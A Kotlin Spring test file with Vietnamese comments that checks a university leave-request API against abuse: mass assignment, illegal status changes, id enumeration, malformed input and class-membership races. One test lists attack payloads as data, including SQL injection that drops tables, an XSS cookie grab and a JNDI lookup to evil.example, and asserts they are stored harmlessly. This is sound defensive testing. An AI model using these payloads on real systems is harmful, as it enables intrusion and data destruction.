package vn.edu.actvn.kstudy.api.leave

import org.assertj.core.api.Assertions.assertThat
import org.junit.jupiter.api.Test
import org.springframework.http.HttpMethod
import org.springframework.test.web.servlet.ResultActions
import org.springframework.test.web.servlet.request.MockMvcRequestBuilders
import org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath
import org.springframework.test.web.servlet.result.MockMvcResultMatchers.status
import java.sql.Timestamp
import java.time.Duration
import java.time.Instant
import java.time.LocalDate

// Lạm dụng logic: mass assignment, chuyển trạng thái trái phép, dò id, đầu vào độc hại, sinh viên bị xóa khỏi lớp.
class LeaveAbuseTest : LeaveAttackTestBase() {

    // ---- mass assignment ----

    @Test
    fun `truong thua trong body gui don (id, status, reviewedBy, classId, createdAt va cac truong khac) bi bo qua hoan toan`() {
        val sessionId = openSession()
        val forged = session(sessionId) + mapOf(
            "id" to 9999, "status" to "APPROVED", "reviewedBy" to teacherId, "reviewNote" to "đã duyệt", "reviewedAt" to "2026-01-01T00:00:00Z",
            "createdAt" to "2000-01-01T00:00:00Z", "classId" to otherClassId, "studentId" to classmateId, "role" to "ADMIN",
            "attachments" to listOf(mapOf("id" to 1, "fileName" to "x.pdf")),
        )
        val created = submit(classId, forged, student).andExpect(status().isCreated)
        val body = created.bodyMap()
        assertThat(body["status"]).isEqualTo("PENDING")
        assertThat(body["reviewNote"]).isNull()
        assertThat(body["reviewedBy"]).isNull()
        assertThat(body["reviewedAt"]).isNull()
        assertThat(body["classId"]).isEqualTo(classId.toInt())
        assertThat(body["studentId"]).isEqualTo(studentId.toInt())
        assertThat(body["attachments"] as List<*>).isEmpty()

        val row = jdbc.queryForMap("SELECT * FROM leave_requests")
        assertThat(row["id"]).isNotEqualTo(9999L)
        assertThat(row["status"]).isEqualTo("PENDING")
        assertThat(row["class_id"]).isEqualTo(classId)
        assertThat(row["student_id"]).isEqualTo(studentId)
        assertThat(row["reviewed_by"]).isNull()
        assertThat(row["reviewed_at"]).isNull()
        assertThat(row["review_note_enc"]).isNull()
        assertThat((row["created_at"] as Timestamp).toInstant()).isEqualTo(clock.instant())
        assertThat(count("SELECT count(*) FROM attendance_records")).isZero()
        assertThat(auditActions()).contains("LEAVE_REQUESTED").doesNotContain("LEAVE_APPROVED", "LEAVE_REJECTED", "ATTENDANCE_EDITED")
    }

    @Test
    fun `sinh vien tu duyet hoac tu choi don cua minh bi chan du co gui them truong gia, khong doi gi trong DB va audit`() {
        val sessionId = openSession()
        val id = createRequest(student, session(sessionId))
        val before = jdbc.queryForMap("SELECT * FROM leave_requests WHERE id = ?", id)
        val auditBefore = auditActions()
        val forged = mapOf("note" to "em tự duyệt", "status" to "APPROVED", "reviewedBy" to studentId, "reviewedAt" to "2026-12-04T00:00:00Z")

        for (token in listOf(student, classmate, otherStudent, outsider)) {
            post("/api/leave-requests/$id/approve", forged, token).andExpect(status().isForbidden)
            post("/api/leave-requests/$id/reject", forged, token).andExpect(status().isForbidden)
        }
        // Các phương thức khác cũng không mở được đường sửa đơn
        for (method in listOf(HttpMethod.PUT, HttpMethod.PATCH, HttpMethod.DELETE)) {
            val r = mockMvc.perform(
                MockMvcRequestBuilders.request(method, "/api/leave-requests/$id").header("Authorization", "Bearer $student")
                    .contentType("application/json").content(mapper.writeValueAsString(forged))
            ).andReturn().response
            assertThat(r.status).describedAs(method.name()).isBetween(400, 499)
        }

        assertThat(jdbc.queryForMap("SELECT * FROM leave_requests WHERE id = ?", id)).isEqualTo(before)
        assertThat(auditActions()).isEqualTo(auditBefore)
        assertThat(count("SELECT count(*) FROM attendance_records")).isZero()
    }

    @Test
    fun `giang vien duyet voi truong gia trong body - trang thai va nguoi duyet do server quyet dinh`() {
        val sessionId = openSession()
        val id = createRequest(student, session(sessionId))
        clock.advance(Duration.ofMinutes(5))
        // Body cố ép: status REJECTED, người duyệt là giảng viên lớp khác, thời điểm duyệt giả
        val res = post(
            "/api/leave-requests/$id/approve",
            mapOf("note" to "ok", "status" to "REJECTED", "reviewedBy" to otherTeacherId, "reviewedAt" to "2000-01-01T00:00:00Z", "studentId" to classmateId),
            teacher,
        ).andExpect(status().isOk).bodyMap()

        assertThat(res["status"]).isEqualTo("APPROVED")
        assertThat(res["reviewedBy"]).isEqualTo(teacherId.toInt())
        val row = jdbc.queryForMap("SELECT * FROM leave_requests WHERE id = ?", id)
        assertThat(row["status"]).isEqualTo("APPROVED")
        assertThat(row["reviewed_by"]).isEqualTo(teacherId)
        assertThat((row["reviewed_at"] as Timestamp).toInstant()).isEqualTo(clock.instant())
        assertThat(row["student_id"]).isEqualTo(studentId)
        // Điểm danh đổi cho đúng chủ đơn, không phải sinh viên giả trong body
        assertThat(attendanceStatus(sessionId, studentId)).isEqualTo("EXCUSED")
        assertThat(attendanceStatus(sessionId, classmateId)).isNull()
    }

    // ---- chuyển trạng thái trái phép ----

    @Test
    fun `don da APPROVED hoac REJECTED khong xu ly lai duoc, ke ca khi doi hanh dong, va khong ghi de diem danh`() {
        val s1 = openSession()
        val s2 = openSession()
        val approved = createRequest(student, session(s1))
        val rejected = createRequest(student, session(s2))
        post("/api/leave-requests/$approved/approve", mapOf("note" to "ok"), teacher).andExpect(status().isOk)
        post("/api/leave-requests/$rejected/reject", mapOf("note" to "thiếu giấy"), teacher).andExpect(status().isOk)
        // Giảng viên chỉnh tay điểm danh sau khi duyệt; duyệt lại không được kéo nó về EXCUSED
        jdbc.update("UPDATE attendance_records SET status = 'PRESENT' WHERE session_id = ? AND student_id = ?", s1, studentId)

        clock.advance(Duration.ofHours(1))
        val fresh = login("gv01") // token cũ đã hết hạn theo đồng hồ test
        val snapshot = jdbc.queryForList("SELECT * FROM leave_requests ORDER BY id")
        val auditBefore = auditActions()
        val attempts = listOf(
            "approve" to approved, "reject" to approved, "approve" to rejected, "reject" to rejected,
        )
        for ((action, id) in attempts) {
            val r = post("/api/leave-requests/$id/$action", mapOf("note" to "đổi ý"), fresh).reply()
            assertThat(r.status).describedAs("$action đơn #$id").isEqualTo(409)
            assertThat(r.code).isEqualTo("LEAVE_NOT_PENDING")
        }

        assertThat(jdbc.queryForList("SELECT * FROM leave_requests ORDER BY id")).isEqualTo(snapshot)
        assertThat(auditActions()).isEqualTo(auditBefore)
        assertThat(attendanceStatus(s1, studentId)).isEqualTo("PRESENT")
        assertThat(attendanceStatus(s2, studentId)).isNull()
    }

    @Test
    fun `ghi chu qua dai bi tu choi va don van PENDING, ghi chu trang thi bo qua`() {
        val sessionId = openSession()
        val id = createRequest(student, session(sessionId))

        post("/api/leave-requests/$id/reject", mapOf("note" to "x".repeat(501)), teacher)
            .andExpect(status().isBadRequest).andExpect(jsonPath("$.code").value("VALIDATION_FAILED"))
        post("/api/leave-requests/$id/approve", mapOf("note" to "x".repeat(501)), teacher).andExpect(status().isBadRequest)
        post("/api/leave-requests/$id/reject", mapOf<String, Any>(), teacher).andExpect(status().isBadRequest).andExpect(jsonPath("$.code").value("NOTE_REQUIRED"))
        post("/api/leave-requests/$id/reject", token = teacher).andExpect(status().isBadRequest) // thiếu hẳn body
        assertThat(requestStatus(id)).isEqualTo("PENDING")
        assertThat(auditActions()).doesNotContain("LEAVE_APPROVED", "LEAVE_REJECTED")

        val ok = post("/api/leave-requests/$id/approve", mapOf("note" to "   "), teacher).andExpect(status().isOk).bodyMap()
        assertThat(ok["reviewNote"]).isNull()
    }

    @Test
    fun `phuong thuc HTTP la khong the sua don (GET approve, PUT, PATCH, DELETE)`() {
        val sessionId = openSession()
        val id = createRequest(student, session(sessionId), file("a.png", png))
        val att = jdbc.queryForObject("SELECT id FROM leave_request_attachments", Long::class.java)!!
        val before = jdbc.queryForList("SELECT * FROM leave_requests")
        val calls = listOf(
            HttpMethod.GET to "/api/leave-requests/$id/approve",
            HttpMethod.GET to "/api/leave-requests/$id/reject",
            HttpMethod.PUT to "/api/leave-requests/$id/approve",
            HttpMethod.DELETE to "/api/leave-requests/$id",
            HttpMethod.PUT to "/api/leave-requests/$id",
            HttpMethod.PATCH to "/api/leave-requests/$id",
            HttpMethod.DELETE to "/api/leave-requests/$id/attachments/$att",
            HttpMethod.POST to "/api/leave-requests/$id/attachments/$att",
            HttpMethod.POST to "/api/leave-requests/$id",
            HttpMethod.PUT to "/api/classes/$classId/leave-requests",
            HttpMethod.DELETE to "/api/classes/$classId/leave-requests",
        )
        for (token in listOf(teacher, student, admin)) {
            for ((method, url) in calls) {
                val r = call(method, url, token).andReturn().response
                assertThat(r.status).describedAs("$method $url bằng ${token.take(5)}").isBetween(400, 499)
            }
        }
        assertThat(jdbc.queryForList("SELECT * FROM leave_requests")).isEqualTo(before)
        assertThat(count("SELECT count(*) FROM leave_request_attachments")).isEqualTo(1)
        assertThat(filesOnDisk()).hasSize(1)
    }

    // ---- dò id (enumeration) ----

    @Test
    fun `id khong ton tai va id cua nguoi khac tra ma loi, body va header giong het nhau`() {
        val sessionId = openSession()
        val created = submit(classId, session(sessionId), student, file("a.png", png)).andExpect(status().isCreated)
        val id = json<Int>(created, "$.id")
        val att = json<Int>(created, "$.attachments[0].id")
        val ghost = 999_999

        // Mỗi cặp: (kẻ dò gọi id THẬT của người khác, cùng kẻ đó gọi id KHÔNG TỒN TẠI)
        val pairs: List<Triple<String, () -> ResultActions, () -> ResultActions>> = listOf(
            Triple("gv lớp khác GET đơn", { get("/api/leave-requests/$id", otherTeacher) }, { get("/api/leave-requests/$ghost", otherTeacher) }),
            Triple("gv lớp khác duyệt", { post("/api/leave-requests/$id/approve", token = otherTeacher) }, { post("/api/leave-requests/$ghost/approve", token = otherTeacher) }),
            Triple(
                "gv lớp khác từ chối",
                { post("/api/leave-requests/$id/reject", mapOf("note" to "x"), otherTeacher) },
                { post("/api/leave-requests/$ghost/reject", mapOf("note" to "x"), otherTeacher) },
            ),
            Triple("gv lớp khác tải tệp", { get("/api/leave-requests/$id/attachments/$att", otherTeacher) }, { get("/api/leave-requests/$ghost/attachments/$att", otherTeacher) }),
            Triple("gv lớp khác xem danh sách lớp", { get("/api/classes/$classId/leave-requests", otherTeacher) }, { get("/api/classes/$ghost/leave-requests", otherTeacher) }),
            Triple("sv cùng lớp GET đơn", { get("/api/leave-requests/$id", classmate) }, { get("/api/leave-requests/$ghost", classmate) }),
            Triple("sv cùng lớp tải tệp", { get("/api/leave-requests/$id/attachments/$att", classmate) }, { get("/api/leave-requests/$ghost/attachments/$att", classmate) }),
            Triple("sv ngoài lớp GET đơn", { get("/api/leave-requests/$id", outsider) }, { get("/api/leave-requests/$ghost", outsider) }),
            Triple("sv lớp khác tải tệp", { get("/api/leave-requests/$id/attachments/$att", otherStudent) }, { get("/api/leave-requests/$ghost/attachments/$att", otherStudent) }),
            Triple(
                "sv ngoài lớp gửi đơn vào lớp A",
                { submit(classId, session(sessionId), outsider) },
                { submit(ghost.toLong(), session(sessionId), outsider) },
            ),
            // Dữ liệu sai định dạng KHÔNG được làm lộ lớp có tồn tại: kiểm tra quyền chạy trước kiểm tra nghiệp vụ
            Triple(
                "sv ngoài lớp gửi đơn sai mục tiêu",
                { submit(classId, mapOf("reason" to reason), outsider) },
                { submit(ghost.toLong(), mapOf("reason" to reason), outsider) },
            ),
        )
        for ((label, real, fake) in pairs) {
            val a = real().reply()
            val b = fake().reply()
            assertThat(a.status).describedAs("$label: mã trạng thái").isEqualTo(404)
            assertThat(b.status).describedAs("$label: mã trạng thái (id ma)").isEqualTo(404)
            assertThat(a.body).describedAs("$label: body").isEqualTo(b.body)
            assertThat(a.headers["Content-Type"]).describedAs("$label: Content-Type").isEqualTo(b.headers["Content-Type"])
            assertThat(a.headers.keys).describedAs("$label: tập header").isEqualTo(b.headers.keys)
        }

        // Phiên của lớp khác và phiên không tồn tại cũng giống hệt nhau (sv hợp lệ của lớp A)
        val foreignSession = openSession(otherClassId, otherTeacher)
        val a = submit(classId, session(foreignSession), student).reply()
        val b = submit(classId, session(ghost.toLong()), student).reply()
        assertThat(a.status).isEqualTo(404)
        assertThat(a.body).isEqualTo(b.body)
        assertThat(a.status).isEqualTo(b.status)

        // Id âm, 0, hoặc đơn của chính mình nhưng tệp không thuộc đơn: đều 404 JSON gọn
        for (odd in listOf("-1", "0")) {
            val r = get("/api/leave-requests/$odd", student).reply()
            assertThat(r.status).isEqualTo(404)
            assertThat(r.body).isEqualTo(get("/api/leave-requests/$ghost", student).reply().body)
        }
        assertThat(requestStatus(id.toLong())).isEqualTo("PENDING")
    }

    // ---- đầu vào độc hại ----

    @Test
    fun `chuoi SQL injection, XSS, template trong ly do chi la du lieu - luu nguyen van, bang con nguyen`() {
        val payloads = listOf(
            "'); DROP TABLE leave_requests; --",
            "' OR '1'='1",
            "1; UPDATE leave_requests SET status='APPROVED'; --",
            "<script>alert(document.cookie)</script>",
            "\${jndi:ldap://evil.example/a}",
            "{{7*7}} #{7*7} <%= 7*7 %>",
            "%s%s%s%n",
            "dòng một\ndòng hai\tcó tab", // xuống dòng và tab được phép trong lý do
        )
        payloads.forEachIndexed { i, payload ->
            val date = LocalDate.now(clock).plusDays(i + 1L).toString()
            val res = submit(classId, mapOf("reason" to payload, "leaveDate" to date), student).reply()
            assertThat(res.status).describedAs("payload #$i: $res").isEqualTo(201)
            assertThat(com.jayway.jsonpath.JsonPath.read<String>(res.body, "$.reason")).isEqualTo(payload)
            assertThat(res.headers["Content-Type"]).startsWith("application/json")
        }
        // Ký tự điều khiển (NUL, BEL, ESC...), ký tự đảo chiều chữ (U+202E) và U+2028 trong lý do bị từ chối 400 ở bước kiểm tra đầu vào
        // (U+200B/ZWJ/U+00AD KHÔNG còn bị chặn ở trường nhiều dòng, xem TextPatterns và S8):
        // trước đây NUL lọt qua (lý do được mã hóa trước khi ghi) nhưng sẽ làm hỏng JSON/hiển thị ở client và log. Không tạo đơn nào.
        listOf("a\u0000b", "a\u0007b", "a\u001Bb", "a\u2028b", "\u202Eabc", "a\u0085b").forEachIndexed { i, bad ->
            val date = LocalDate.now(clock).plusDays(40L + i).toString()
            val res = submit(classId, mapOf("reason" to bad, "leaveDate" to date), student).reply()
            assertThat(res.status).describedAs("ký tự cấm #$i: $res").isEqualTo(400)
            assertThat(res.code).isEqualTo("VALIDATION_FAILED")
        }
        assertThat(count("SELECT count(*) FROM leave_requests")).isEqualTo(payloads.size.toLong())
        assertThat(count("SELECT count(*) FROM leave_requests WHERE status = 'PENDING'")).isEqualTo(payloads.size.toLong())
        // Đọc lại từ danh sách: vẫn nguyên văn và vẫn là JSON
        val list = get("/api/leave-requests/me?size=100", student).andExpect(status().isOk).andReturn().response
        assertThat(list.contentType).startsWith("application/json")
        assertThat(com.jayway.jsonpath.JsonPath.read<List<String>>(list.getContentAsString(Charsets.UTF_8), "$.items[*].reason")).containsExactlyInAnyOrderElementsOf(payloads)
    }

    @Test
    fun `tham so truy van va duong dan doc hai bi tu choi 4xx, khong bao gio 5xx, khong ro ri SQL`() {
        val sessionId = openSession()
        val id = createRequest(student, session(sessionId))
        val bad = listOf(
            "/api/leave-requests/me?status=PENDING' OR '1'='1",
            "/api/leave-requests/me?status=PENDING;DROP TABLE leave_requests",
            "/api/leave-requests/me?status=pending",
            "/api/leave-requests/me?page=1;DROP",
            "/api/leave-requests/me?size=abc",
            "/api/leave-requests/me?page=99999999999999999999",
            "/api/leave-requests/$id OR 1=1",
            "/api/leave-requests/abc",
            "/api/leave-requests/99999999999999999999",
            "/api/leave-requests/$id/attachments/1 OR 1=1",
        )
        for (url in bad) {
            val r = get(url, student).reply()
            assertThat(r.status).describedAs("GET $url -> $r").isBetween(400, 404)
            assertThat(r.body.lowercase()).describedAs(url).doesNotContain("select ", "syntax", "postgres", "hibernate", "exception", "jdbc", "leave_requests")
        }
        // Tham số số học lạ nhưng hợp lệ: được kẹp lại, không lỗi
        for (url in listOf("/api/leave-requests/me?size=-5", "/api/leave-requests/me?size=0", "/api/leave-requests/me?size=1000000", "/api/leave-requests/me?page=-9")) {
            val r = get(url, student).reply()
            assertThat(r.status).describedAs(url).isEqualTo(200)
        }
        val big = get("/api/leave-requests/me?size=1000000", student).andReturn().response.getContentAsString(Charsets.UTF_8)
        assertThat(com.jayway.jsonpath.JsonPath.read<Int>(big, "$.size")).isLessThanOrEqualTo(100)
        assertThat(count("SELECT count(*) FROM leave_requests")).isEqualTo(1)
    }

    @Test
    fun `yeu cau multipart hong hoac sai kieu bi 4xx, khong tao don, khong 500`() {
        val sessionId = openSession()
        val auth = "Bearer $student"
        val url = "/api/classes/$classId/leave-requests"
        fun multipart(vararg parts: org.springframework.mock.web.MockMultipartFile) =
            MockMvcRequestBuilders.multipart(url).header("Authorization", auth).also { b -> parts.forEach { b.file(it) } }
        fun part(name: String, type: String?, content: String) = org.springframework.mock.web.MockMultipartFile(name, null, type, content.toByteArray())

        val responses = listOf(
            "thiếu phần data" to mockMvc.perform(multipart(part("files", "image/png", "x"))),
            "data không phải JSON" to mockMvc.perform(multipart(part("data", "application/json", "{không phải json"))),
            "data là text/plain" to mockMvc.perform(multipart(part("data", "text/plain", """{"reason":"x","sessionId":$sessionId}"""))),
            "sessionId là chuỗi SQL" to mockMvc.perform(multipart(part("data", "application/json", """{"reason":"x","sessionId":"1 OR 1=1"}"""))),
            "leaveDate sai định dạng" to mockMvc.perform(multipart(part("data", "application/json", """{"reason":"x","leaveDate":"2026-12-04'; --"}"""))),
            "reason là object" to mockMvc.perform(multipart(part("data", "application/json", """{"reason":{"${'$'}ne":null},"sessionId":$sessionId}"""))),
            "reason null" to mockMvc.perform(multipart(part("data", "application/json", """{"reason":null,"sessionId":$sessionId}"""))),
            "JSON rỗng" to mockMvc.perform(multipart(part("data", "application/json", "{}"))),
            "body JSON thường thay cho multipart" to mockMvc.perform(
                MockMvcRequestBuilders.post(url).header("Authorization", auth).contentType("application/json").content("""{"reason":"x","sessionId":$sessionId}""")
            ),
            "sessionId âm" to mockMvc.perform(multipart(part("data", "application/json", """{"reason":"x","sessionId":-1}"""))),
        )
        for ((label, result) in responses) {
            val r = result.reply()
            assertThat(r.status).describedAs("$label -> $r").isBetween(400, 499)
            assertThat(r.body.lowercase()).describedAs(label).doesNotContain("exception", "hibernate", "jackson", "at vn.edu")
        }
        assertThat(count("SELECT count(*) FROM leave_requests")).isZero()
    }

    @Test
    fun `ngay nghi - bien duoi 30 ngay va tren 60 ngay tinh tu hom nay`() {
        // Giờ test là 02:00 UTC = 09:00 ở Việt Nam, cùng ngày 2026-12-04 theo cả hai múi giờ. Biên nửa đêm theo giờ Việt Nam
        // được kiểm riêng trong LeaveDateWindowTest (MutableClock.withZone giờ tôn trọng múi giờ).
        fun leave(date: String) = submit(classId, mapOf("reason" to reason, "leaveDate" to date), student)

        leave("2026-11-04").andExpect(status().isCreated)                                 // đúng -30 ngày
        leave("2026-11-03").andExpect(status().isBadRequest).andExpect(jsonPath("$.code").value("INVALID_DATE"))
        leave("2027-02-02").andExpect(status().isCreated)                                 // đúng +60 ngày
        leave("2027-02-03").andExpect(status().isBadRequest).andExpect(jsonPath("$.code").value("INVALID_DATE"))
        leave("2027-06-02").andExpect(status().isBadRequest).andExpect(jsonPath("$.code").value("INVALID_DATE")) // +180 ngày: trước đây được phép
        leave("9999-12-31").andExpect(status().isBadRequest)
        leave("0001-01-01").andExpect(status().isBadRequest)
        assertThat(count("SELECT count(*) FROM leave_requests")).isEqualTo(2)
    }

    // ĐÃ SỬA (trước đây 500): tham số page rất lớn làm offset vượt Integer.MAX_VALUE, Spring Data ném lỗi.
    // Giờ Paging.request chặn trần page = 10.000 và trả 400 INVALID_PAGE.
    @Test
    fun `page qua lon khong duoc gay loi 500`() {
        for (url in listOf("/api/leave-requests/me?page=2147483647", "/api/leave-requests/me?page=107374183&size=100")) {
            val r = get(url, student).reply()
            assertThat(r.status).describedAs(url).isEqualTo(400)
            assertThat(r.code).describedAs(url).isEqualTo("INVALID_PAGE")
        }
        for (url in listOf("/api/classes/$classId/leave-requests?page=2147483647", "/api/classes/$classId/leave-requests?page=107374183&size=100")) {
            val r = get(url, teacher).reply()
            assertThat(r.status).describedAs(url).isEqualTo(400)
            assertThat(r.code).describedAs(url).isEqualTo("INVALID_PAGE")
        }
        // Đúng trần thì vẫn phục vụ được (danh sách rỗng), trên trần 1 đơn vị thì 400
        val atLimit = get("/api/leave-requests/me?page=10000&size=100", student).reply()
        assertThat(atLimit.status).isEqualTo(200)
        assertThat(get("/api/leave-requests/me?page=10001", student).reply().status).isEqualTo(400)
    }

    // ---- sinh viên bị xóa khỏi lớp sau khi gửi đơn ----

    @Test
    fun `sinh vien bi xoa khoi lop sau khi gui don - duyet don gan phien bi 409, tu choi van duoc, don gan ngay duoc duyet nhung khong doi diem danh`() {
        val sessionId = openSession()
        val sessionReq = createRequest(student, session(sessionId), file("a.png", png))
        val sessionReq2 = createRequest(classmate, session(sessionId))
        val dateReq = createRequest(student, mapOf("reason" to reason, "leaveDate" to LocalDate.now(clock).plusDays(2).toString()))
        val att = jdbc.queryForObject("SELECT id FROM leave_request_attachments", Long::class.java)!!

        call(HttpMethod.DELETE, "/api/admin/classes/$classId/members/$studentId", admin).andExpect(status().isNoContent)
        val auditBefore = auditActions()

        // 1) Duyệt đơn gắn phiên: bị chặn, đơn vẫn PENDING, không tạo/sửa điểm danh, không ghi audit duyệt
        post("/api/leave-requests/$sessionReq/approve", token = teacher)
            .andExpect(status().isConflict).andExpect(jsonPath("$.code").value("STUDENT_NOT_IN_CLASS"))
        assertThat(requestStatus(sessionReq)).isEqualTo("PENDING")
        assertThat(attendanceStatus(sessionId, studentId)).isNull()
        assertThat(jdbc.queryForObject("SELECT reviewed_by FROM leave_requests WHERE id = ?", Long::class.java, sessionReq)).isNull()
        assertThat(auditActions()).isEqualTo(auditBefore)

        // 2) Đơn của bạn cùng lớp vẫn bình thường (lỗi của một đơn không lan sang đơn khác)
        post("/api/leave-requests/$sessionReq2/approve", token = teacher).andExpect(status().isOk)
        assertThat(attendanceStatus(sessionId, classmateId)).isEqualTo("EXCUSED")

        // 3) Từ chối đơn của sinh viên đã rời lớp thì được (không đụng điểm danh)
        post("/api/leave-requests/$sessionReq/reject", mapOf("note" to "Em đã rời lớp"), teacher).andExpect(status().isOk)
        assertThat(requestStatus(sessionReq)).isEqualTo("REJECTED")

        // 4) GHI LẠI HÀNH VI: đơn gắn NGÀY của sinh viên đã rời lớp vẫn duyệt được (200). Không kiểm tra membership
        //    vì duyệt đơn theo ngày không đổi điểm danh; chỉ là trạng thái đơn.
        post("/api/leave-requests/$dateReq/approve", token = teacher).andExpect(status().isOk).andExpect(jsonPath("$.status").value("APPROVED"))
        assertThat(attendanceStatus(sessionId, studentId)).isNull()

        // 5) Sinh viên đã rời lớp vẫn xem và tải được đơn/tệp CỦA CHÍNH MÌNH, nhưng không gửi được đơn mới vào lớp
        get("/api/leave-requests/$sessionReq", student).andExpect(status().isOk)
        get("/api/leave-requests/me", student).andExpect(status().isOk).andExpect(jsonPath("$.totalItems").value(2))
        get("/api/leave-requests/$sessionReq/attachments/$att", student).andExpect(status().isOk)
        submit(classId, mapOf("reason" to reason, "leaveDate" to LocalDate.now(clock).plusDays(5).toString()), student).andExpect(status().isNotFound)
        val newSession = openSession()
        submit(classId, session(newSession), student).andExpect(status().isNotFound)

        // 6) Thêm lại vào lớp thì gửi và duyệt đơn mới được bình thường
        post("/api/admin/classes/$classId/members", mapOf("studentIds" to listOf(studentId)), admin).andExpect(status().isOk)
        val again = createRequest(student, session(newSession))
        post("/api/leave-requests/$again/approve", token = teacher).andExpect(status().isOk)
        assertThat(attendanceStatus(newSession, studentId)).isEqualTo("EXCUSED")
    }

    @Test
    fun `sinh vien bi xoa khoi lop trong luc giang vien dang duyet - khong bao gio ra trang thai nua voi`() {
        val sessionId = openSession()
        val id = createRequest(student, session(sessionId))

        val replies = runConcurrently(
            listOf(
                { post("/api/leave-requests/$id/approve", token = teacher).reply() },
                { call(HttpMethod.DELETE, "/api/admin/classes/$classId/members/$studentId", admin).reply() },
            )
        )
        val approve = replies[0]
        assertThat(replies[1].status).isEqualTo(204)
        // Chỉ có hai kết quả hợp lệ: duyệt xong trước khi xóa (200 + EXCUSED) hoặc bị chặn (409 + không có điểm danh)
        when (approve.status) {
            200 -> {
                assertThat(requestStatus(id)).isEqualTo("APPROVED")
                assertThat(attendanceStatus(sessionId, studentId)).isEqualTo("EXCUSED")
            }
            409 -> {
                assertThat(approve.code).isEqualTo("STUDENT_NOT_IN_CLASS")
                assertThat(requestStatus(id)).isEqualTo("PENDING")
                assertThat(attendanceStatus(sessionId, studentId)).isNull()
            }
            else -> throw AssertionError("Kết quả không hợp lệ: $approve")
        }
        assertThat(auditService.verifyChain().valid).isTrue()
    }

    // ---- ghi lại hành vi: duyệt đơn ghi đè điểm danh đã có ----

    @Test
    fun `duyet don ghi de ca PRESENT thanh EXCUSED va ghi audit gia tri cu (hanh vi theo hop dong, giang vien chiu trach nhiem)`() {
        val sessionId = openSession()
        jdbc.update(
            "INSERT INTO attendance_records (session_id, student_id, status, method, checked_in_at, updated_at) VALUES (?, ?, 'PRESENT', 'QR', now(), now())",
            sessionId, studentId,
        )
        val id = createRequest(student, session(sessionId))

        post("/api/leave-requests/$id/approve", token = teacher).andExpect(status().isOk)

        assertThat(attendanceStatus(sessionId, studentId)).isEqualTo("EXCUSED")
        val edited = jdbc.queryForObject("SELECT details FROM audit_logs WHERE action = 'ATTENDANCE_EDITED'", String::class.java)!!
        assertThat(edited).contains("\"from\":\"PRESENT\"", "\"to\":\"EXCUSED\"")
        // Từ chối thì giữ nguyên PRESENT
        val s2 = openSession()
        jdbc.update(
            "INSERT INTO attendance_records (session_id, student_id, status, method, checked_in_at, updated_at) VALUES (?, ?, 'PRESENT', 'QR', now(), now())",
            s2, studentId,
        )
        val rej = createRequest(student, session(s2))
        post("/api/leave-requests/$rej/reject", mapOf("note" to "Em có mặt rồi mà"), teacher).andExpect(status().isOk)
        assertThat(attendanceStatus(s2, studentId)).isEqualTo("PRESENT")
    }
}
